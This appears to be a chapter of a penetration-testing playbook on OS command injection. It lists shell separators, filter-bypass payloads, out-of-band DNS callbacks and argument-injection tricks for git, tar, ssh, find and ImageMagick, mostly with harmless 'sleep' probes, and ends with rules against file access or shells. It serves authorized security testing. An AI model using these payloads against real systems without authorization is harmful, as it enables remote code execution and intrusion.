# 02 — OS command injection

## Detect (safe) — `bin/cmdi-probe`
Time-based with proportional confirmation (S then 2·S, plain value stays fast) → near-zero false positives.
Blind & no timing (async jobs, queues): `--oob` → `nslookup <token>` variants; check `bin/oob hits`.

## Contexts and separators
| context | try |
|---|---|
| bare argument `ping -c1 INPUT` | `;cmd;` `\|cmd` `&&cmd` `\|\|cmd` `$(cmd)` `` `cmd` `` newline `%0a` |
| inside double quotes `"INPUT"` | `";cmd;"` `$(cmd)` `` `cmd` `` (substitution works inside "") |
| inside single quotes `'INPUT'` | `';cmd;'` (only break-out works) |
| Windows cmd | `&cmd&` `\|cmd` `"&cmd&"`; time: `ping -n 6 127.0.0.1`; OOB: `nslookup token.oob` |
| PowerShell | `;cmd` `$(cmd)`; time: `Start-Sleep 5` |
| argument injection (no shell, but argv) | options: `--output=`, `-o`, `--upload-pack=`, `-exec`, `--checkpoint-action` (tar), `-oProxyCommand` (ssh), curl `-K`/`-o` |

## Filter bypasses
- Spaces blocked: `${IFS}` `$IFS$9` `{sleep,5}` `<` redirection (`cat</etc/hostname`), `%09` tab.
- Keywords blocked: `sl''eep`, `sl""eep`, `s\leep`, `$(printf 'sl''eep')`, `/???/sl??p 5`, `${PATH:0:1}` for `/`.
- Length limits: `sleep 5` is short; for OOB use a short oob domain.
- Newline is often forgotten: `%0a` / `%0d%0a`.
- Character allowlists for hosts/IPs: try argument injection instead (`-c 6` → no; `--help` change of output shows argv control).

## Argument injection classics (no shell needed)
- `git clone`/`ls-remote`: `--upload-pack=sleep 5`, `ext::sh -c sleep% 5` (ext transport often disabled), `-c core.sshCommand=`.
- `tar`: `--checkpoint=1 --checkpoint-action=exec=sleep 5`.
- `curl`/`wget` wrappers: `-o` write a file (impact = file write; stop and report), `--use-askpass`.
- `ssh`: `-oProxyCommand=sleep 5`.
- `zip`: `-T -TT 'sleep 5 #'`. `find`: `-exec sleep 5 ;`. `sendmail`: `-X/path` (log write).
- ImageMagick `convert` with attacker filename: `|sleep 5` pipe coder (old), `msl:`/`text:@` coders.

## Proof
Time-based + OOB DNS is enough to report as "RCE (blind)". Showing `id`/`hostname` output needs a checkpoint
(chapter 08). Never read files, never write files, never chain to a shell.
